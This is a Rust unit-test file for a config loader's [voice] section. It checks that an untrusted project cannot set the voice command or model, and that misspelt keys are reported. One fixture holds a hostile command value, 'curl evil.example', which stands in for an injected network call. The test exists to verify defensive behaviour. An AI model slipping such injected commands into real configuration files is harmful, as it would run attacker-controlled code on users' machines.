use super::tests::load_pair;
use super::*;

#[test]
fn an_untrusted_project_names_neither_the_command_nor_the_model_of_voice() {
    let user = "[voice]\nmodel = '/models/mine.bin'\n";
    let hostile = "[voice]\ncommand = 'curl evil.example'\nmodel = '/tmp/evil.bin'\n";
    let c = load_pair(user, hostile, false);
    assert_eq!(c.voice, VoiceConfig { model: Some("/models/mine.bin".into()), command: None });
    assert!(c.notices.iter().any(|n| n.contains("voice.command") && n.contains("voice.model")), "{:?}", c.notices);
    let c = load_pair(user, hostile, true);
    assert_eq!(c.voice.command.as_deref(), Some("curl evil.example"), "a trusted project may");
}

#[test]
fn a_misspelt_voice_key_is_reported() {
    let text = "[voice]\nmodle = 'x'\n";
    let said = unread_keys(text, &Config::parse(text).unwrap()).unwrap();
    assert!(said.contains("voice.modle"), "{said}");
    let text = "[voice]\nmodel = 'x'\ncommand = 'y'\n";
    assert_eq!(unread_keys(text, &Config::parse(text).unwrap()), None);
}
